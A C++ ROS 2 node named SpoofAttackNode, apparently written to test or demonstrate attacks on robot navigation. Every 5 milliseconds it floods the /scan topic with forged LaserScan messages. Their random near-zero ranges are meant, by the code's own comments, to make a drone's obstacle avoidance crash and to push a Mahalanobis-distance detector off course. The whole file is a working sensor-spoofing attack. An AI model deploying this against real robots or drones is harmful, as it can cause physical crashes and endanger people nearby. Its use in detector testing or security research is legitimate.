#include <rclcpp/rclcpp.hpp>
#include <sensor_msgs/msg/laser_scan.hpp>
#include <cmath>
#include <vector>

class SpoofAttackNode : public rclcpp::Node {
public:
    SpoofAttackNode() : Node("spoof_attack_node") {
        scan_pub_ = this->create_publisher<sensor_msgs::msg::LaserScan>("/scan", 100);
        RCLCPP_WARN(this->get_logger(), "🔥 LAUNCHING SENSOR SPOOFING ATTACK 🔥");

        // High frequency erratic scan publishing to trigger Mahalanobis distance drift
        timer_ = this->create_wall_timer(std::chrono::milliseconds(5),
            [this]() {
                auto msg = sensor_msgs::msg::LaserScan();
                msg.header.stamp = this->now();
                msg.header.frame_id = "base_link";
                msg.angle_min = -M_PI;
                msg.angle_max = M_PI;
                msg.angle_increment = M_PI / 180.0; // 360 points
                msg.range_min = 0.1;
                msg.range_max = 12.0;

                // Create completely erratic, invalid ranges to spoof obstacle collision
                for (int i = 0; i < 360; ++i) {
                    // Random spikes right in front of the drone (0.1m) to trigger avoidance crashes
                    if (std::rand() % 10 > 5) {
                        msg.ranges.push_back(0.1 + ((std::rand() % 10) / 100.0));
                    } else {
                        msg.ranges.push_back(std::numeric_limits<float>::infinity());
                    }
                }

                scan_pub_->publish(msg);
            });
    }

private:
    rclcpp::Publisher<sensor_msgs::msg::LaserScan>::SharedPtr scan_pub_;
    rclcpp::TimerBase::SharedPtr timer_;
};

int main(int argc, char** argv) {
    rclcpp::init(argc, argv);
    rclcpp::spin(std::make_shared<SpoofAttackNode>());
    rclcpp::shutdown();
    return 0;
}
